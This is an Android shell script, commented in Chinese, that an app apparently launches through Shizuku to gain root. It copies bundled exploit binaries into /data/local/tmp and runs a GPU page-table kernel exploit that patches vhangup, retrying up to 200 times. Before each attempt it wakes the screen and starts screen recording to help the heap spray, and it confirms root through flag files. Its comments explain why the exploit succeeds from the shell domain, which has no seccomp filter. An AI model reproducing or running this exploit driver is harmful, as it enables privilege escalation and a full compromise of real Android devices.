#!/system/bin/sh
# =============================================================================
# UAR GPU Root Helper -- Shizuku (shell, UID 2000, seccomp_filters=0) edition
# 由 App 通过 Shizuku.newProcess 以 shell 身份启动
# 参数: $1=libdir(nativeLibraryDir), $2=workdir (/data/local/tmp), $3=max attempts
# 说明: Shizuku shell 域 Seccomp_filters=0，exploit 的 vhangup(syscall 58)
#       不会被 seccomp SIGSYS 拦截（这正是 untrusted_app 域失败的原因）。
# =============================================================================
LIBDIR="$1"
WORK="${2:-/data/local/tmp}"
MAX="${3:-200}"
LOG="$WORK/uar_root.log"
STATUS="/sdcard/UAR_STATUS.txt"
FLAG1="$WORK/UAR_ROOT_OK"
FLAG2="/sdcard/UAR_ROOT_OK"
BOOTFILE="/sdcard/UAR_ROOT_BOOTID.txt"
CUR_BOOT=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d '\r\n')

exec >>"$LOG" 2>&1

# ---- 自检模式: 存在 /data/local/tmp/uar_selftest 时仅验证 shell 域身份后退出 ----
if [ -f "$WORK/uar_selftest" ]; then
  echo "=== SELFTEST (Shizuku shell) ==="
  echo "uid: $(id)"
  echo "context: $(cat /proc/self/attr/current 2>/dev/null)"
  echo "seccomp: $(grep -i seccomp /proc/self/status | tr '\n' ' ')"
  echo "SELFTEST_OK context=$(cat /proc/self/attr/current 2>/dev/null) uid=$(id -u) seccomp=$(grep -i '^Seccomp:' /proc/self/status)" > /sdcard/UAR_SELFTEST.txt
  echo "SELFTEST_OK $(date)" > "$STATUS"
  exit 0
fi

echo ""
echo "=== UAR GPU Root Helper (Shizuku shell mode) $(date) ==="
echo "id: $(id)"
echo "context: $(cat /proc/self/attr/current 2>/dev/null)"
echo "seccomp: $(grep -i seccomp /proc/self/status | tr '\n' ' ')"
echo "libdir: $LIBDIR"
echo "workdir: $WORK"

# ---- 已命中过（仅同一启动周期有效）则直接复用结果，不再重跑 GPU exploit ----
if [ -f "$FLAG1" ] || [ -f "$FLAG2" ]; then
  OLD_BOOT=$(cat "$BOOTFILE" 2>/dev/null | tr -d '\r\n')
  if [ -n "$CUR_BOOT" ] && [ "$OLD_BOOT" = "$CUR_BOOT" ]; then
    echo ""
    echo "=== ALREADY ROOTED (same boot) $(date) ==="
    echo "root id: $(cat /sdcard/UAR_ROOT_ID.txt 2>/dev/null)"
    echo "SUCCESS (already) $(date)" > "$STATUS"
    exit 0
  fi
  echo "stale root flags from a previous boot detected, cleaning..."
fi

# 清旧标志
rm -f "$FLAG1" "$FLAG2" "$BOOTFILE" "$STATUS" /sdcard/UAR_ROOT_ID.txt /sdcard/UAR_ROOT_DATE.txt 2>/dev/null
echo "RUNNING (shizuku shell) $(date)" > "$STATUS"

# 把需要的二进制复制到可写工作目录（shell 域对 /data/local/tmp 有写权限）
EXP="$WORK/uar_exploit"
ROOTME="$WORK/uar_rootme"
cp -f "$LIBDIR/libexploit.so" "$EXP" || echo "cp exploit failed"
cp -f "$LIBDIR/librootme.so" "$ROOTME" || echo "cp rootme failed"
chmod 755 "$EXP" "$ROOTME" 2>/dev/null
ls -l "$EXP" "$ROOTME"

ROOT_CMD_VAL="echo ok > $FLAG1; echo ok > $FLAG2; id > /sdcard/UAR_ROOT_ID.txt; date > /sdcard/UAR_ROOT_DATE.txt"

i=0
while [ "$i" -lt "$MAX" ]; do
  i=$((i+1))
  echo "--- attempt $i/$MAX $(date +%H:%M:%S) ---"
  echo "RUNNING attempt $i/$MAX $(date +%H:%M:%S)" > "$STATUS"

  # 唤醒 + 常亮（GPU 堆喷需屏幕亮且图形活跃）
  input keyevent KEYCODE_WAKEUP 2>/dev/null
  svc power stayon true 2>/dev/null
  screenrecord --time-limit 2 "$WORK/.uar_w.mp4" >/dev/null 2>&1 &
  sleep 1

  # exploit 打穿 GPU 页表后 patch vhangup; ROOT_CMD 在 root 上下文执行
  OUT=$(ROOT_CMD="$ROOT_CMD_VAL" timeout 110 "$EXP" 2>&1)
  echo "$OUT" | grep -E "GPU R/W ready|patched|uid=0|exhausted|stext|signal|ROOT_CMD" | head -10

  if [ -f "$FLAG1" ] || [ -f "$FLAG2" ]; then
    echo "=== SUCCESS at attempt $i $(date) ==="
    echo "$CUR_BOOT" > "$BOOTFILE"
    echo "root id: $(cat /sdcard/UAR_ROOT_ID.txt 2>/dev/null)"
    echo "id via rootme:"
    echo "id" | "$ROOTME" 2>&1 | head -5
    echo "SUCCESS attempt=$i" > "$STATUS"
    exit 0
  fi
  echo "attempt $i failed, retrying..."
  sleep 1
done

echo "=== FAILED after $MAX attempts $(date) ==="
echo "FAILED after $MAX attempts (device may reboot on panic)" > "$STATUS"
exit 1
